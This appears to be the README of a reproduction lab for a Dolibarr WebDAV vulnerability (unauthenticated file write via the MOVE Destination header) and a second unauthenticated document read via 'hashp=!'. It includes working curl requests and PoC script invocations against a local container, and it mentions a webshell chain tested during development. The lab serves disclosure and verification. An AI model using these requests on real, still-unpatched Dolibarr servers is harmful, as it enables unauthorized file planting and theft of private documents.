# CVE-2026-142691 — Dolibarr WebDAV: unauthenticated file write outside the public dir

An unauthenticated user can write a file into any directory the Dolibarr web
process can reach, by uploading it to the WebDAV public directory and then
moving it with a `Destination` header the server never authorises. Affects
Dolibarr 8.0.0 through **24.0.4**, which is the current release. Published by
VulnCheck; not found here. The analysis is in
[`report/CVE-2026-142691.md`](report/CVE-2026-142691.md).

**Pre-condition: `DAV_ALLOW_PUBLIC_DIR` must be on.** It is off by default and
the vendor's own vector marks it `AT:P` (Attack Requirements: Present). This lab
turns it on, because without it there is nothing to reproduce — and says so
rather than pretending the default install is vulnerable.

## What the lab shows

```bash
docker run -itd -p 127.0.0.1:8091:80 -e DOLI_URL_ROOT=http://127.0.0.1:8091 \
       --name doli yixuan/dolibarr:24.0.4

python3 poc/poc.py --target http://127.0.0.1:8091 --expect vulnerable \
                   --exec "docker exec doli cat"
```

```
  kind     check                                              observed  expected  verdict
  --------------------------------------------------------------------------------------
  control  GET /dav/fileserver.php/public/ (alive)            HTTP 200  HTTP 200  OK
  control  GET /private/ without credentials                  HTTP 401  HTTP 401  OK
  control  PUT public/poc_a_*.txt (no credentials)            HTTP 201  HTTP 201  OK
  exploit  MOVE public -> private, no dot segments            HTTP 201  HTTP 201  OK
  control  GET private/poc_a_*.txt without credentials        HTTP 401  HTTP 401  OK
  control  PUT public/poc_b_*.txt (no credentials)            HTTP 201  HTTP 201  OK
  exploit  MOVE with 5 dot segments -> /var/tmp               HTTP 201  HTTP 201  OK
  exploit  read back /var/tmp/poc_b_*.txt content             present   present   OK
REPRO_VERDICT: PASS ...
```

`poc.py` needs no access to the container. `--exec` is optional: it adds the
on-disk readback, which is the only row that proves the file actually landed.
Without it the verdict rests on HTTP status codes and the script says so.

### There are two bugs here, not one

The advisory describes the encoded-dot-segment path. Measured separately:

| | dot segments | reaches | needs authentication |
|---|---|---|---|
| **A** cross-directory move inside the DAV tree | **no** | `private/`, `temp/`, `ecm/` | no |
| **B** escape the DAV root | yes | any writable path | no |

A is the one to worry about: moving a file from `public/` to `private/`
unauthenticated needs no encoding trick at all — just a `Destination` naming the
other directory. If you test only for `%2e%2e`, you will miss it.

## The single most misleading thing about this bug

**The request path does not work as a vector; the `Destination` header does.**

Apache normalises the request path before PHP runs. A `GET` with `%2e%2e` in the
URL arrives at PHP already collapsed, no longer matches the `public` check, and
gets 401. The `Destination` header is never normalised by Apache, so it reaches
Sabre intact and the traversal happens there.

Two consequences for anyone re-testing this:

- `curl` also normalises dot segments by default. Use `--path-as-is`, or you are
  testing the normalised URL and will wrongly conclude the bug is not there.
- A test that only exercises the request path is not testing this vulnerability.

## What this lab does NOT show: RCE

The advisory's headline consequence is planting a PHP file for remote code
execution. **Under the vendor image's default permissions this is not reachable,
and this lab does not claim it.**

The image ends with `chmod -R u-w /var/www/html`. Measured in the running
container: **0 writable directories** under `/var/www/html`. The web process
runs as `www-data`, so it cannot write a PHP file into the webroot, whatever the
DAV layer allows.

The file *write* is real and unauthenticated — it reaches anything `www-data`
can write (`/var/tmp`, the documents volume, other apps' writable dirs). Turning
it into execution additionally needs a writable-and-executable path, which the
stock image deliberately does not provide. Deployments that relax that
permission re-open the RCE path; that is who the 9.2 severity is about.

During development the full chain was made to run with the webroot temporarily
opened (`GET /shell2.php` → `RCE-OK-www-data`). That demonstrates the chain, not
the shipped image, and the report says so in those words.

## Two limits on the vendor claim

- **No fixed release exists.** 24.0.4 was published 2026-11-25; the fix (PR
  #43743) merged 2026-12-01. The advisory's range genuinely includes the newest
  release — verified by diffing the 24.0.4 tag against the advisory's blob.
- **The fixed build is not delivered here.** The user elected not to build it.
  The fix is analysed from the released diff; the vulnerable side is verified end
  to end with a capture. `poc.py --expect fixed` is implemented and its expected
  behaviour is stated, but no fixed image ships with this lab.

## Image

`yixuan/dolibarr:24.0.4` — one container, MariaDB + Apache + Dolibarr, built
from the stock 24.0.4 release tarball. Both services in one container because
the use case is `docker run -itdP` and go.

| | |
|---|---|
| Port | **80** in the container (`--port 80` for `verify-image.sh`) |
| Landing page | `/` → HTTP 200 |
| Admin | `admin` / `adminpass` |
| Database | `dolidb`, user `doli` / `dolipass` (localhost only) |
| Env overrides | `DOLI_URL_ROOT`, `DOLI_DB_NAME`, `DOLI_DB_USER`, `DOLI_DB_PASSWORD`, `DOLI_ADMIN_LOGIN`, `DOLI_ADMIN_PASSWORD` |
| Volumes | `/var/lib/mysql` (database), `/var/www/documents` (documents + DAV dirs) |

`DOLI_URL_ROOT` should match the URL you actually browse to, or Dolibarr's
generated links point at the wrong host.

`docker port doli` after `-P` — the host port changes on every re-create.

## Running it

```bash
docker load -i yixuan-dolibarr-24.0.4.tar
sha256sum -c yixuan-dolibarr-24.0.4.tar.sha256

docker run -itd -p 127.0.0.1:8091:80 -e DOLI_URL_ROOT=http://127.0.0.1:8091 \
       --name doli yixuan/dolibarr:24.0.4

# first start installs Dolibarr into MariaDB; ~60s
docker logs -f doli | grep -E '^\[entrypoint\]|^\[seed\]'
```

Wait for `[entrypoint] starting apache`. Then:

```bash
curl --noproxy '*' -o /dev/null -w '%{http_code}\n' http://127.0.0.1:8091/    # 200

# control: private/ needs auth
curl --noproxy '*' -o /dev/null -w '%{http_code}\n' \
     http://127.0.0.1:8091/dav/fileserver.php/private/                          # 401

# the bypass, in three requests, no credentials anywhere
H=http://127.0.0.1:8091/dav/fileserver.php
curl --noproxy '*' -X PUT  --data-binary 'x'  "$H/public/one.txt"              # 201
curl --noproxy '*' -X MOVE -H "Destination: $H/private/one.txt" "$H/public/one.txt"   # 201
docker exec doli ls -la /var/www/documents/dav/private/one.txt                  # it is there
```

`--noproxy '*'` is required on this host: a global proxy hijacks loopback-mapped
ports otherwise.

### Re-creating the container

Nothing in this bug is process state that persists across requests, so unlike
some labs you can re-run the PoC freely. But each run writes files into
`public/` and the target directory; to get a clean slate:

```bash
docker rm -f doli && docker run -itd ...    # new volumes-backed state
```

The PoC uses a random tag per run, so re-runs do not collide.

## What it does NOT show

- **No RCE** under default permissions (§above) — the webroot is not writable.
- **No fixed build** is delivered; `--expect fixed` is implemented but untested
  against a shipped artefact.
- **`DAV_ALLOW_PUBLIC_DIR` is on** in this lab. It is off by default. That is
  the vendor's own `AT:P` pre-condition, not something this lab invented, but it
  is a requirement.
- **No EC M directory tested.** The DAV module can also expose `ecm/`; the lab
  enables only the public directory.

## Warning

The default credentials are weak and the DAV public directory is, by design,
unauthenticated read/write. Bind to loopback as above. Never expose this image
to an untrusted network.

## Second vulnerability in the same image: unauthenticated file read via `hashp`

The image carries a **second, unrelated** unauthenticated file read that is not
in the 190 CVE records NVD holds for Dolibarr — it is a failed backport. The fix
(PR #44033) landed on `develop`; the 24.0 branch shipped without it, so 24.0.4
is still vulnerable to the original issue. Full analysis:
[`report/Dolibarr-24.0.4-hashp.md`](report/Dolibarr-24.0.4-hashp.md).

`document.php` defines `NOLOGIN` on `isset($_GET["hashp"])`, then sanitises the
same parameter to empty with `GETPOST('hashp','aZ09')`. So `hashp=%21` runs the
page anonymously while `$hashp` is empty, and any modulepart that grants read
unconditionally serves its directory:

```bash
docker exec doli sh -c 'echo SENTINEL > /var/www/documents/mycompany/poc_sentinel.txt'
curl --noproxy '*' -G --data-urlencode 'hashp=!' \
     --data-urlencode 'modulepart=mycompany' \
     --data-urlencode 'file=poc_sentinel.txt' \
     http://127.0.0.1:8091/document.php     # -> SENTINEL, no credentials
```

without `hashp`, the same request returns the login page — that pair is the
whole proof.

```bash
python3 poc/poc_hashp.py --target http://127.0.0.1:8091 --expect vulnerable \
        --marker SENTINEL
```

**Scope: documents tree only.** `..` is normalised away, so this reads the
instance's private documents (`documents/mycompany/`, `companylogo`, and
`documents/users/0/`), not arbitrary files — `file=../../../../etc/passwd`
returns "does not exist", and the PoC asserts that as a control row.

**It does not chain with the DAV bug.** That one writes into
`documents/dav/private/`; this one can only read moduleparts that map to their
own directory, so it cannot read `dav/private/`. Tested, does not work.

## One more finding, and two dead ends

Three commits landed on `master` after 24.0.4;
[`report/post-24.0.4-fixes.md`](report/post-24.0.4-fixes.md) checks whether each
is exploitable. One is, two are not, and the two are worth knowing about because
their commit messages read like security fixes:

- **`bfaef2fc` — real, disclosure only.** The public payment page
  (`public/payment/newpayment.php`) prints the failed `Commande::fetch()` error
  verbatim, SQL included. Reaching it needs a valid `securekey` (derived from a
  random install-time token), so the practical path is a customer reopening a
  payment link for a deleted order — not a blind attacker. No injection: `ref` is
  escaped.
- **`54cfb372` — not a vulnerability.** The webhook API required a permission the
  module never declared, so **administrators were refused too**. Measured: admin
  403, low-priv 403, while `/users` behaves normally. The fix widens access.
- **`def12f0e` — not a vulnerability.** Passing `'tasks'` instead of `'task'`
  builds a query against a table that does not exist; the code returns `false` on
  query failure, i.e. fails closed. The fix widens access.

## Layout

```
poc/poc.py                              CVE-2026-142691; --expect vulnerable|fixed
poc/poc_hashp.py                        hashp file read; --expect vulnerable|fixed
captures/CVE-2026-142691-24.0.4.pcap    frame-level evidence for the DAV run
captures/poc-run-vulnerable.txt         PoC stdout for that run
captures/Dolibarr-24.0.4-hashp-read.pcap  frames for the hashp run
captures/poc-hashp-run.txt              PoC stdout for that run
report/CVE-2026-142691.md               DAV analysis, line pinning, deviations
report/Dolibarr-24.0.4-hashp.md         hashp analysis + backport history
report/post-24.0.4-fixes.md             three later fixes: 1 real, 2 not
docker/fix_44033.diff                   upstream patch used for the fixed run
```

The image definition and the release tarball stay with the lab environment; what
is reproducible from this directory is the claim.
